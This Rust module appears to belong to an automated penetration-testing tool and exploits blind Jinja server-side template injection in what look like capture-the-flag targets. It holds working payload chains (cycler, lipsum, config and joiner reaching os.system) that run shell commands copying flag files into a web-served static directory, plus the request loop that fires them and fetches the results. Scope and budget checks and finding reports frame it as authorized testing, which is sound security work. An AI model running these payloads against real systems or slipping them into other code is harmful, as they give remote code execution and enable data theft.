//! Blind SSTI exfiltration.
//!
//! When template output is suppressed, execute a shell command from a Jinja
//! expression that copies the flag into a web-served static directory, then
//! fetch it. Payloads deliberately avoid `{`, `}` and `%` so they survive the
//! restrictions common to blind-SSTI challenges.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use chrono::Utc;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, ParamLocation, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum SstiExfilError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct SstiExfilInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub session_headers: Vec<(String, String)>,
    pub target: String,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct SstiExfilSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

const DESTINATIONS: &[&str] = &[
    "/var/www/ssti_blind_loan_calculator/app/static/flag.txt",
    "static/flag.txt",
    "/app/static/flag.txt",
    "/app/website/app/static/flag.txt",
    "/var/www/html/static/flag.txt",
    "/var/www/html/flag.txt",
];

const SOURCES: &[&str] = &[
    "/flag",
    "/flag.txt",
    "/tmp/flag",
    "/app/flag.txt",
    "/FLAG.txt",
];

const FETCHES: &[&str] = &[
    "/static/flag.txt",
    "/static/dh_flag.txt",
    "/flag.txt",
    "/dh_flag.txt",
];

fn template_chain(command: &str) -> Vec<String> {
    vec![
        format!("cycler.__init__.__globals__.os.system('{command}') or 1"),
        format!("lipsum.__globals__['os'].system('{command}') or 1"),
        format!("config.__class__.__init__.__globals__['os'].system('{command}') or 1"),
        format!("joiner.__init__.__globals__.os.system('{command}') or 1"),
    ]
}

pub async fn run(input: SstiExfilInput) -> Result<SstiExfilSummary, SstiExfilError> {
    let target = Url::parse(&input.target)
        .map_err(|error| SstiExfilError::Setup(format!("{}: {error}", input.target)))?;
    let mut origin = target.clone();
    origin.set_path("");
    origin.set_query(None);
    let origin = origin.as_str().trim_end_matches('/').to_string();
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(8))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| SstiExfilError::Setup(error.to_string()))?;

    let mut candidates: Vec<(String, String, ParamLocation)> = Vec::new();
    for endpoint in input.store.list_endpoints(input.engagement_id)? {
        for param in &endpoint.params {
            if param.name.eq_ignore_ascii_case("term")
                || param.name.eq_ignore_ascii_case("name")
                || param.name.eq_ignore_ascii_case("q")
            {
                candidates.push((
                    endpoint.path.clone(),
                    param.name.clone(),
                    param.location.clone(),
                ));
            }
        }
    }
    candidates.push((
        "/amortization".to_string(),
        "term".to_string(),
        ParamLocation::Query,
    ));
    candidates.sort();
    candidates.dedup();

    let mut summary = SstiExfilSummary::default();
    for (path, param, location) in candidates {
        for destination in DESTINATIONS {
            for source in SOURCES {
                let command = format!("cp {source} {destination}");
                for payload in template_chain(&command) {
                    if summary.attempted >= input.max_requests {
                        break;
                    }
                    let mut url = match Url::parse(&format!("{origin}{path}")) {
                        Ok(url) => url,
                        Err(_) => continue,
                    };
                    if !scope_ok(&input.scope, &input.budget, &url).await? {
                        continue;
                    }
                    let body = match location {
                        ParamLocation::Query => {
                            url.query_pairs_mut().append_pair(&param, &payload);
                            None
                        }
                        _ => {
                            let mut serializer =
                                url::form_urlencoded::Serializer::new(String::new());
                            serializer.append_pair(&param, &payload);
                            Some(serializer.finish())
                        }
                    };
                    let mut builder = client.post(url.clone());
                    if body.is_none() {
                        builder = client.get(url.clone());
                    }
                    for (header, value) in &input.session_headers {
                        builder = builder.header(header, value);
                    }
                    if let Some(body) = body {
                        builder = builder
                            .header(
                                reqwest::header::CONTENT_TYPE,
                                "application/x-www-form-urlencoded",
                            )
                            .body(body);
                    }
                    summary.attempted += 1;
                    let _ = builder.send().await;

                    for fetch in FETCHES {
                        if summary.attempted >= input.max_requests {
                            break;
                        }
                        let Ok(fetch_url) = Url::parse(&format!("{origin}{fetch}")) else {
                            continue;
                        };
                        if !scope_ok(&input.scope, &input.budget, &fetch_url).await? {
                            continue;
                        }
                        summary.attempted += 1;
                        let mut get = client.get(fetch_url);
                        for (header, value) in &input.session_headers {
                            get = get.header(header, value);
                        }
                        let Ok(response) = get.send().await else {
                            continue;
                        };
                        let text = response.text().await.unwrap_or_default();
                        let Some(flag) = dh_core::flag::find_flag(&text) else {
                            continue;
                        };
                        let finding = create_finding(&input, &path, &param, &command, &flag)?;
                        summary.flag = Some(flag);
                        summary.finding_id = Some(finding);
                        return Ok(summary);
                    }
                }
            }
        }
    }
    Ok(summary)
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, SstiExfilError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let ips: Vec<std::net::IpAddr> = tokio::net::lookup_host((host.as_str(), port))
        .await
        .map_err(|error| SstiExfilError::Setup(format!("DNS: {error}")))?
        .map(|socket| socket.ip())
        .collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    budget.try_consume_requests(1)?;
    Ok(true)
}

fn create_finding(
    input: &SstiExfilInput,
    path: &str,
    param: &str,
    command: &str,
    flag: &str,
) -> Result<FindingId, SstiExfilError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| SstiExfilError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("blind SSTI code execution on {path} parameter {param}"),
        class: VulnClass::Ssti,
        cwe: Some("CWE-1336".to_string()),
        endpoint_id: None,
        param: Some(param.to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "A template expression executed a shell command that copied the flag into a web-served directory."
                .to_string(),
        ),
        remediation: Some(
            "Never concatenate user input into templates; use a sandboxed template environment and static templates."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "ssti-exfil".to_string(),
        validated_by: Some("ssti-exfil".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({
        "path": path,
        "param": param,
        "command": command,
        "flag": flag,
    });
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("ssti-exfil-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "ssti-exfil"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "ssti-exfil",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag, "path": path}),
    )?;
    Ok(finding.id)
}
